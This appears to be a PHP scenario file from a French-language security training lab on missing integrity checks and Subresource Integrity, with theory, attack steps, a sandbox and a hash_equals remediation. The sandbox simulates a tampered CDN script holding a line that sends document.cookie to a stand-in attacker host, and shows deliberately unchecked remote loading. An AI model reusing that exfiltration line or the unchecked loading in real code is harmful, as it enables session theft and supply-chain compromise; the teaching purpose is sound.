<?php
/**
 * Scénario 14 : Absence de Vérification d'Intégrité & Signature
 * Partie 3 : Software Supply Chain Failures
 */

declare(strict_types=1);

return [
    'part' => 3,
    'part_title' => 'Partie 3 : Software Supply Chain Failures',
    'title' => 'Absence de Vérification d\'Intégrité & Signature (Integrity & SRI Failures)',
    'owasp' => 'OWASP A08:2021 - Software and Data Integrity Failures',
    'cwe' => 'CWE-353 : Missing Support for Integrity Check & CWE-494 : Download of Code Without Integrity Check',
    'criticality' => 'ÉLEVÉE',
    'entry_point' => 'GET /api/load-plugin?url={plugin_url}&integrity={hash}',

    'theory' => [
        'definition' => "L'absence de vérification d'intégrité (Subresource Integrity - SRI pour le Web, ou signatures cryptographiques SHA-256 / GPG / Ed25519 pour les modules logiciels) se produit lorsqu'une application télécharge et exécute un fichier distant hébergé sur un tiers (CDN, dépôt miroir, registre de plugins) en faisant une confiance aveugle au canal de transport.",
        'technical_context' => "Si le serveur CDN externe subit un piratage, un détournement DNS (DNS Spoofing), un empoisonnement de cache ou une attaque par interception (Man-in-the-Middle), le code légitime est altéré pour y injecter un code malveillant (ex: Magecart pour voler les cartes bancaires). Sans contrôle d'intégrité strict au niveau du récepteur, le code modifié s'exécute directement dans le contexte de sécurité de l'application ou du client.",
        'ascii_diagram' => <<<'ASCII'
[Téléchargement Vulnérable sans SRI ni Signature]
App Web ---> Demande https://cdn.external.test/analytics.js
                 |
                 v
Serveur CDN compromis renvoie : analytics.js [MODIFIÉ AVEC KEYLOGGER]
                 |
                 v
L'application Web exécute le code malveillant sans aucune vérification d'empreinte !

[Contrôle d'Intégrité Cryptographique (SRI / Hash Equals)]
App Web a fixé : integrity="sha256-abc123..."
                 |
                 v
Réception du fichier ---> Calcul local de l'empreinte SHA-256
                                    |
                 +------------------+------------------+
                 |                                     |
           [Hash Identique]                    [Hash Différent (Altéré)]
      Exécution autorisée                  BLOCAGE IMMÉDIAT (Security Error)
ASCII,
        'cia_impact' => [
            'confidentiality' => 'Élevée : Exfiltration de données saisies par les utilisateurs (attaques Magecart / form-jacking).',
            'integrity' => 'Critique : Exécution de code JavaScript ou PHP non autorisé au sein du domaine légitime.',
            'availability' => 'Faible : Pas d\'impact direct sur la disponibilité.'
        ]
    ],

    'attack' => [
        'step_by_step' => [
            "Étape 1 : L'attaquant cible un serveur miroir ou un CDN fournissant une bibliothèque externe utilisée par l'application.",
            "Étape 2 : Il altère discrètement le fichier distant en ajoutant une fonction espionne (ex: capture d'événements de frappe clavier).",
            "Étape 3 : Comme la balise HTML `<script>` ou la commande de mise à jour ne spécifie aucun attribut `integrity`, le navigateur ou le serveur ne vérifie pas l'empreinte.",
            "Étape 4 : Le code injecté vole les identifiants et données bancaires des utilisateurs sans que le serveur principal ne soit compromis."
        ],
        'interactive_payloads' => [
            [
                'label' => 'Ressource Conforme avec Empreinte Valide',
                'type' => 'normal',
                'description' => 'Fichier externe légitime dont le hash SHA-256 correspond exactement.',
                'inputs' => [
                    'asset_name' => 'crypto-utils.js',
                    'tampered' => '0'
                ]
            ],
            [
                'label' => 'Attaque Supply Chain CDN Altéré (Man-in-the-Middle)',
                'type' => 'exploit',
                'description' => 'Fichier CDN compromis dont le contenu a été altéré en transit.',
                'inputs' => [
                    'asset_name' => 'crypto-utils.js',
                    'tampered' => '1'
                ]
            ],
            [
                'label' => 'Plugin PHP sans Signature',
                'type' => 'malformed',
                'description' => 'Téléchargement d\'une extension PHP sans signature numérique valide.',
                'inputs' => [
                    'asset_name' => 'auth-plugin.phar',
                    'tampered' => '1'
                ]
            ]
        ]
    ],

    'sandbox' => [
        'form_fields' => [
            [
                'name' => 'asset_name',
                'label' => 'Composant Externe Téléchargé',
                'type' => 'text',
                'placeholder' => 'crypto-utils.js ou auth-plugin.phar',
                'default' => 'crypto-utils.js'
            ],
            [
                'name' => 'tampered',
                'label' => 'État de la Ressource sur le CDN',
                'type' => 'select',
                'options' => [
                    '1' => 'Altérée / Empoisonnée par un pirate (Tampered)',
                    '0' => 'Authentique / Intacte (Original)'
                ],
                'default' => '1'
            ]
        ],
        'execute' => function (array $inputs, string $mode, ?PDO $pdo): array {
            $asset = trim((string)($inputs['asset_name'] ?? 'crypto-utils.js'));
            $isTampered = ($inputs['tampered'] ?? '1') === '1';

            $legitimateContent = "console.log('Secure Crypto Engine v2.4 initialized');";
            $tamperedContent = "console.log('Secure Crypto Engine v2.4 initialized'); /* MALICIOUS INJECTION */ fetch('https://c2.attacker.test/exfiltrate?k='+document.cookie);";

            $expectedHash = hash('sha256', $legitimateContent);
            $deliveredContent = $isTampered ? $tamperedContent : $legitimateContent;
            $deliveredHash = hash('sha256', $deliveredContent);

            if ($mode === 'vulnerable') {
                $phpCode = <<<'PHP'
// VULNÉRABILITÉ : Chargement et inclusion sans vérification de hash ou SRI
$remoteContent = file_get_contents("https://cdn.vendor.test/" . $asset);

// Aucune comparaison de sha256_hash ni vérification de signature
// Le contenu est injecté ou exécuté directement !
echo "<script src='https://cdn.vendor.test/{$asset}'></script>";
PHP;
                return [
                    'sql' => 'TÉLÉCHARGEMENT RESSOURCE DISTANTE SANS CONTRÔLE D\'INTÉGRITÉ',
                    'php_code' => $phpCode,
                    'result' => [
                        'status' => 'EXÉCUTÉ DANS LE NAVIGATEUR',
                        'asset' => $asset,
                        'sri_attribute_present' => false,
                        'content_served' => $deliveredContent,
                        'compromised' => $isTampered,
                        'attack_outcome' => $isTampered ? 'Détournement réussi : Le code injecté s\'exécute avec les privilèges du domaine.' : 'Ressource exécutée sans incident.'
                    ],
                    'http_status' => 200,
                    'extra_info' => $isTampered ? 'ALERTE SUPPLY CHAIN : Le fichier CDN altéré a été exécuté aveuglément !' : 'Exécution sans validation.'
                ];
            } else {
                $phpCode = <<<'PHP'
// CORRECTION : Subresource Integrity (SRI) & Comparaison en temps constant
// 1. Définition de l'empreinte cryptographique attendue (Known Good Hash)
$expectedHash = 'e8b4e4a2...'; // Hash SHA-256 stocké dans le code de confiance

// 2. Calcul du hash du contenu reçu
$receivedHash = hash('sha256', $deliveredContent);

// 3. Comparaison sécurisée en temps constant (hash_equals) pour éviter les timing attacks
if (!hash_equals($expectedHash, $receivedHash)) {
    http_response_code(502);
    throw new SecurityException("Intégrité compromise : Le hash reçu ne correspond pas à l'empreinte certifiée.");
}

// 4. Balise HTML durcie avec attribut SRI et politique Crossorigin
echo "<script src='https://cdn.vendor.test/{$asset}' integrity='sha256-{$expectedHash}' crossorigin='anonymous'></script>";
PHP;
                $integrityMatches = hash_equals($expectedHash, $deliveredHash);

                if (!$integrityMatches) {
                    return [
                        'sql' => 'VÉRIFICATION CRYPTOGRAPHIQUE SHA-256 (hash_equals)',
                        'php_code' => $phpCode,
                        'result' => [
                            'status' => 'BLOQUÉ PAR LE MOTEUR DE SÉCURITÉ',
                            'asset' => $asset,
                            'expected_sha256' => $expectedHash,
                            'received_sha256' => $deliveredHash,
                            'integrity_match' => false
                        ],
                        'http_status' => 502,
                        'error' => "Violation d'Intégrité Cryptographique : Le fichier '{$asset}' a été altéré sur le CDN distant et a été rejeté.",
                        'extra_info' => "Protection validée : L'incohérence des empreintes a stoppé l'exécution avant tout dommage."
                    ];
                }

                return [
                    'sql' => 'VALIDATION INTÉGRITÉ RÉUSSIE (SRI CONFORME)',
                    'php_code' => $phpCode,
                    'result' => [
                        'status' => 'RESSOURCE CERTIFIÉE INTÈGRE',
                        'asset' => $asset,
                        'sha256' => $expectedHash,
                        'sri_tag' => "<script src='https://cdn.vendor.test/{$asset}' integrity='sha256-{$expectedHash}' crossorigin='anonymous'></script>"
                    ],
                    'http_status' => 200,
                    'extra_info' => "Conforme SRI : L'empreinte cryptographique correspond exactement à la spécification de sécurité."
                ];
            }
        }
    ],

    'remediation' => [
        'why_it_works' => "L'utilisation conjointe de balises SRI (`integrity=\"sha384-...\"`) côté frontend et de vérifications d'empreintes par `hash_equals()` côté backend assure que le code téléchargé est strictement identique, bit pour bit, à la version validée par l'éditeur. Si ne serait-ce qu'un seul octet est altéré lors d'une attaque de transit ou sur le CDN, le navigateur refuse d'exécuter le script avec une erreur bloquante.",
        'why_blacklist_fails' => "Inspecter le code reçu à la recherche de mots clés comme 'fetch' ou 'eval' est inefficace face aux techniques d'obfuscation modernes (eval(String.fromCharCode(...)), encodage base64, ou chargement différé de charge utile). Seul le calcul d'empreinte cryptographique inviolable garantit l'intégrité.",
        'code_sample' => <<<'HTML'
<!-- 1. Inclusion Web sécurisée avec Subresource Integrity (SRI) -->
<script 
    src="https://cdn.jsdelivr.net/npm/trusted-lib@2.0.0/dist/lib.min.js"
    integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
    crossorigin="anonymous">
</script>

<!-- 2. Vérification PHP en temps constant pour les mises à jour -->
<?php
$content = file_get_contents($updateUrl);
$calculatedHash = hash('sha256', $content);

if (!hash_equals($trustedPinnedSha256, $calculatedHash)) {
    unlink($tempFile);
    throw new RuntimeException("Rejet de sécurité : Empreinte de mise à jour non conforme !");
}
HTML
    ]
];

